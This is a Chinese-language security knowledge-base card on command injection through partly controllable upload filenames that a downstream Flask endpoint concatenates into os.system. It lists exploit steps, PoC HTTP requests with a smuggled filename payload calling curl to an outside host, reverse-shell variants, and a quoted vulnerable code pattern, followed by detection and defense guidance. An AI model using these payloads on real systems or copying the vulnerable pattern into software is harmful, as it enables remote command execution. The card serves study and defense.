---
id: web-generic-command-injection-upload-filename-os-system
title: 上传文件名部分可控 + 下游 os.system 拼接命令：文件名内 ; 与 ${IFS} 注入执行任意命令
type: scenario
domain: web
path: web/generic
technique: upload-filename-shell-metachar-command-injection
tags:
- python
- flask
- file-upload
- filename-injection
- command-injection
- os-system
- ifs
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V892
  verified_at: '2026-11-17T06:38:34+08:00'
  notes: 已对照原文全文与13张图片核对：图01 配置管理远程地址、图02 _update_request（url=**update+route、requests.post）、图03/04 Burp 将 POST /IndexRouter 改 301 Location 到 evilhost、图05 分层架构、图06 POST /api/doc 用 mkstemp 随机名不可控、图07 301 跳 /api/doc?doc_file_path=/etc/passwd 任意文件删除、图08 /api/doc GET 代码 doc_file_path→os.path.exists→cmd="/opt/work/bin/doctool --docfile=%s"%doc_file_path→os.system→os.remove、图09 target_upload 的 file_pre=splitext(file.name)[0] 与 file_name=file_pre_时间戳.txt 返回完整路径、图10 演示文件名分号需保留（echo gagaga > ";whoami;.txt"; cat \;whoami\;.txt）、图11/12 上传与 301、图13 服务器日志出现 curl/7.29.0 请求（命令执行旁证），均与正文一致。修正两处：1) PoC 上传文件名与响应路径原缺尾分号，与其自身步骤4/原文最终 payload『;curl${IFS}rce.me;_<时间戳>.txt』矛盾，已按图10/原文改为 filename=";curl${IFS}rce.me;.txt"、响应 path 含『rce.me;_』并同步一句话结论/原理示例；2) 变体与关联中原引用卡 web-generic-ssrf-requests-auto-redirect-post-to-get-amplification 不存在（悬空链接），已改指既有卡 web-generic-ssrf-short-form-ip-302-post-to-get 与 web-generic-ssrf-curl-307-308-method-preserve-internal-post。文章为代码审计案例无组件受影响版本，未设 affected_versions 正确。dedup：ctf-web-file-path-cmdinj
    为 file_path 参数双用（open+os.system）不同机制，baijiacms 等为不同应用/下游，非重复。未验证点：未接触目标系统复跑整链。
url: /docs/web/generic/web-generic-command-injection-upload-filename-os-system/
draft: false
kb_aliases:
- 文件名命令注入
- file_pre 文件名注入
- os.system 拼接 doc_file_path
- 分号 ${IFS} 命令注入
- 上传文件名 RCE
---

## 一句话结论

上传接口若用用户源文件名的一部分（如 `os.path.splitext(file.name)[0]` 得到 `file_pre`）拼接时间戳生成落盘文件名，文件名即可部分可控；当另一个接口把该文件路径通过 `%s` 拼进 `os.system("/opt/work/bin/doctool --docfile=%s" % doc_file_path)` 且只检查 `os.path.exists` 时，攻击者上传名为 `;curl${IFS}rce.me;.txt` 一类文件（splitext 去掉 `.txt` 后保存为 `;curl${IFS}rce.me;_<时间戳>.txt`），再让下游接口接收该真实存在的路径，shell 会把文件名中的分号当作命令分隔符执行其后的命令，`${IFS}` 展开为空格绕过词法限制，从而获得命令执行。

## 原理

- **文件名可控点**：Flask 上传处理中 `file = request.files['file']; file_pre = os.path.splitext(file.name)[0]`；文件名 `";curl${IFS}rce.me;.txt"` 的 splitext 结果仍是 `;curl${IFS}rce.me;`（只去掉最后的 `.txt`，保留末尾分号），随后 `file_name = file_pre + "_" + str(int(round(time.time()*1000))) + ".txt"`，保存路径为 `UPLOADFILES_DIR/target_file/<user>/<file_name>` 并原样返回给用户。因此落盘文件名与完整路径都可计算。
- **Linux 文件名允许 shell 元字符**：`;`、`$`、`{`、`}`、空格（除 `/` 与 NUL 外几乎任意字节）都能出现在文件名中；`os.path.exists` 只判断路径存在，不会因文件名含元字符而拒绝。
- **命令拼接点**：`doc_file_path = request.args.get('doc_file_path','')`；`if not os.path.exists(doc_file_path): return error`；`cmd = "/opt/work/bin/doctool --docfile=%s" % doc_file_path; os.system(cmd); os.remove(doc_file_path)`。`os.system` 经 `/bin/sh -c` 执行，路径未加引号，文件名中的 `;` 截断原命令，其后内容作为新命令执行。
- **`${IFS}` 的作用**：shell 词法层面不能直接写空格（会被拆成参数/文件名），`${IFS}` 引用内部字段分隔符（默认空格、制表、换行），展开后相当于空格，使 `curl${IFS}rce.me` 变成 `curl rce.me`，同时保持文件名字面量仍是可创建的文件名。
- **为什么需要「文件存在」**：接口先做 exists 校验，所以攻击者必须先通过上传接口让该恶意文件名真实落盘；上传返回的完整路径（含时间戳）就是下游要传的 `doc_file_path`，两者共享同一可预测命名规则，使链条闭合。
- 该模式并不限于 Python：任何「文件名部分可控 + 下游用字符串拼 shell 命令」的组合都一样成立；危害取决于下游是否经过 shell。

## 触发条件

- 存在上传接口：文件名（至少扩展名前的主体）可控，落盘位置可预测，或接口返回完整保存路径。
- 下游功能把文件路径拼进 shell 命令（`os.system`/`system`/`popen`/反引号等），未加引号、未用参数数组。
- 下游只做文件存在性等弱校验，且执行用户有对应权限。
- 服务运行于类 Unix 系统（`${IFS}` 与文件名元字符可用）；文件名长度受文件系统限制（通常 255 字节）。

## 利用步骤

1. 审计/探测上传接口的命名规则：确认 `file_pre`（源文件名去扩展名）参与拼接、时间戳后缀与保存目录，并记录接口返回的完整路径。
2. 构造恶意文件名上传，例如文件内容任意，源文件名取 `;curl${IFS}rce.me;.txt`（保留末尾分号，`splitext` 只去掉最后 `.txt`）；落盘名变为 `;curl${IFS}rce.me;_<时间戳>.txt`，路径如 `/opt/work/files/target_file/<user>/;curl${IFS}rce.me;_<时间戳>.txt`。
3. 记下时间戳与返回路径（或按 `time.time()*1000` 推算）。
4. 向下游接口传入该路径（原文为 `GET /api/doc?doc_file_path=/opt/work/files/target_file/admin/;curl${IFS}rce.me;_<时间戳>.txt`）。
5. 服务端 `os.path.exists` 通过后执行 `doctool --docfile=<path>`，shell 在 `;` 处截断并执行 `curl${IFS}rce.me`（`${IFS}` 展开为空格），后续 `_<时间戳>.txt` 作为多余命令/参数处理；用 DNS/HTTP 回连或写文件验证命令执行。
6. 授权测试后删除上传文件并清理。

## PoC

```http
POST /upload/ HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary

------WebKitFormBoundary
Content-Disposition: form-data; name="file"; filename=";curl${IFS}rce.me;.txt"
Content-Type: text/plain

gagaga
------WebKitFormBoundary--
```

```http
# 响应返回真实路径（示例）
{"code":200,"data":{"data":{"name":";curl${IFS}rce.me;.txt","path":"/opt/work/files/target_file/admin/;curl${IFS}rce.me;_1623123227304.txt"},"status":true},"error":null}
```

```http
GET /api/doc?doc_file_path=/opt/work/files/target_file/admin/;curl${IFS}rce.me;_1623123227304.txt HTTP/1.1
Host: 127.0.0.1:8848
```

```text
# 实际 shell 解释（示意）
/opt/work/bin/doctool --docfile=/opt/work/files/target_file/admin/
curl${IFS}rce.me    # -> curl rce.me
_1623123227304.txt
```

## 变体与关联

- 变体：文件名中使用 `$IFS`、`${IFS:0:1}`、反引号、`$(...)`、换行等；命令可用 wget/curl/nc 反弹 shell 或写入文件。
- 变体：无上传接口时，可用日志/临时文件名注入（请求路径、User-Agent 写入文件名等）达到「文件名可控」。
- 入口 SSRF 侧见 [[web-generic-ssrf-short-form-ip-302-post-to-get]]（302 把 POST 转 GET 访问内网）与 [[web-generic-ssrf-curl-307-308-method-preserve-internal-post]]（301/302/303 转 GET、307/308 保留方法的 SSRF 放大语义；本链中 requests 默认跟随 30X）。
- 同类命令拼接/filename 相关：[[web-python-comfyui-impact-pack-upload-filename-traversal-startup-rce]]、[[web-generic-command-injection-wget-argument-injection-newline-body-file-exfil]]。

## 检测与防御

- 防御：服务端重命名上传文件（随机 UUID，不保留用户文件名）；只保存扩展名白名单内的文件；用 `subprocess` 参数数组或专用库调用外部程序，不经过 shell；对路径做 `realpath` 并限制在上传目录。
- 防御：下游接口校验 `doc_file_path` 属于允许目录、拒绝含 shell 元字符/换行的路径。
- 检测：上传文件名包含 `;`、`$`、`{`、`` ` ``、换行等元字符；文件系统出现含 shell 语法的文件名；Web 进程调用 `/bin/sh` 执行含分号/`${IFS}` 的 argv；异常外连（curl/wget）。
- 响应：删除恶意文件、排查命令执行痕迹、审计同类拼接点。
